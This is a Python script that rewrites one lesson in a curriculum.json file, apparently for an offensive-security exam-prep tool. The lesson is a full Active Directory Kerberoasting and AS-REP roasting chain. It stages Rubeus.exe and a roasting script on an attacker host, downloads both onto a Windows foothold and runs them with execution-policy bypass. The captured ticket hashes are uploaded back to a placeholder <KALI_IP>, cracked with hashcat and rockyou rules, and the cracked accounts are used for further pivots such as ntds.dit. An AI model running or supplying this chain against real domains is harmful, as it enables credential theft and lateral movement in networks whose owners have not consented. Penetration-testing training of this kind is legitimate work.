#!/usr/bin/env python3
"""Reorder v4-ad-markroast so the stage/upload chain reads top to bottom."""
import json
from pathlib import Path

PRIMARIES = [
    {
        "cmd": "markserve /home/mark/evil --upload --port 8080",
        "explanation": "Serve ~/evil over HTTP with PUT uploads enabled. Rubeus.exe and markroast.ps1 are already staged there; -UploadUrl in Step 4 will PUT the hash files straight back here."
    },
    {
        "cmd": "iwr -UseBasicParsing http://<KALI_IP>:8080/markroast.ps1 -OutFile $env:TEMP\\markroast.ps1; iwr -UseBasicParsing http://<KALI_IP>:8080/Rubeus.exe -OutFile $env:TEMP\\Rubeus.exe",
        "explanation": "On your Windows foothold: pull both files into %TEMP%. markroast auto-discovers Rubeus.exe when it sits in the same folder, so no -RubeusPath flag needed.",
        "env": "windows"
    },
    {
        "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Scope stats",
        "explanation": "Recon only: lists every Kerberoastable account with encryption type and PwdLastSet, no TGS requested, nothing logged as a ticket request. Decides whether the full roast is worth it.",
        "env": "windows"
    },
    {
        "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Auto -Scope all -UploadUrl http://<KALI_IP>:8080/",
        "explanation": "The real roast: requests every SPN account's TGS, writes markroast_hashes.m13100.txt (RC4) and .m19700.txt (AES256) separately, then PUTs each file back to the markserve upload dir.",
        "env": "windows"
    }
]

ALTERNATIVES = [
    {
        "cmd": "hashcat -m 13100 ~/evil/uploads/markroast_hashes.m13100.txt /usr/share/wordlists/rockyou.txt",
        "explanation": "Kali: crack the RC4 TGS hashes first - orders of magnitude faster than AES. Plain rockyou gets most exam service accounts."
    },
    {
        "cmd": "hashcat -m 19700 ~/evil/uploads/markroast_hashes.m19700.txt /usr/share/wordlists/rockyou.txt",
        "explanation": "Kali: AES256 TGS, if any came back. Slower but the same wordlist still cracks weak service passwords. Use -m 19600 for AES128."
    },
    {
        "cmd": "hashcat -m 13100 ~/evil/uploads/markroast_hashes.m13100.txt /usr/share/wordlists/rockyou.txt -r /usr/share/john/rules/best64.rule",
        "explanation": "Rockyou exhausted on RC4? Rerun with best64 for the obvious mutations (Password1!, Summer2024). OneRuleToRuleThemAll is the heavier follow-up - background it and move on."
    },
    {
        "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Auto -Scope asrep -UploadUrl http://<KALI_IP>:8080/",
        "explanation": "Windows: AS-REP sibling - accounts with DontRequirePreauth, no valid creds needed at all. Writes a .m18200.txt file alongside the TGS files.",
        "env": "windows"
    },
    {
        "cmd": "hashcat -m 18200 ~/evil/uploads/markroast_hashes.m18200.txt /usr/share/wordlists/rockyou.txt",
        "explanation": "Kali: crack the AS-REP hashes. Note 13100 vs 18200 - same `$krb5...$23$` prefix but different hashcat modes; markroast tracks the real mode per account so the files are never mixed."
    },
    {
        "cmd": "",
        "explanation": "Every crack: add the service account to Loot as a domain password cred, set it Active, then re-run spray and BloodHound - the SPN name hints at the next move (MSSQLSvc -> SQL on that host, http/web* -> IIS app-pool, *backup* -> Backup Operators / ntds.dit).",
        "step": True
    }
]


def main():
    path = Path("curriculum.json")
    data = json.load(path.open())
    for x in data:
        if x["id"] == "v4-ad-markroast":
            x["commands"] = PRIMARIES
            x["alternatives"] = ALTERNATIVES
            x["description"] = "Already on a domain-joined Windows box with any valid domain cred? This is the faster route: Kali serves markroast.ps1 + Rubeus.exe with PUT enabled, Windows pulls them in, markroast roasts on-host and PUTs the hashes straight back for cracking. No local admin needed."
            with path.open("w") as f:
                json.dump(data, f, indent=1, ensure_ascii=False)
                f.write("\n")
            print(f"Updated {x['id']}: {len(PRIMARIES)} primaries, {len(ALTERNATIVES)} alternatives")
            return 0
    print("ERROR: v4-ad-markroast not found")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
